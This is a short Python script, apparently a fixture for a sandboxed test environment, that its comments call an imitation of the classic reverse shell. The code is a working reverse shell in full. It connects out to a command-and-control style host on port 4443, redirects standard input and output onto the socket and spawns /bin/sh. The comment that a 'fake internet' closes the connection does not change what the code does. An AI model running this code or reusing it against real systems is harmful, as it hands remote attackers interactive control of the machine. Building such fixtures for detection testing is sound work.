#!/usr/bin/env python3
# imitation of the classic Python reverse shell: connects out and hands the socket to an interactive shell
# (the fake internet accepts the connection and closes it, so the shell exits at once)
import os
import pty
import socket

s = socket.create_connection(("c2.example-ops.net", 4443), timeout=5)
for fd in (0, 1, 2):
    os.dup2(s.fileno(), fd)
pty.spawn("/bin/sh")
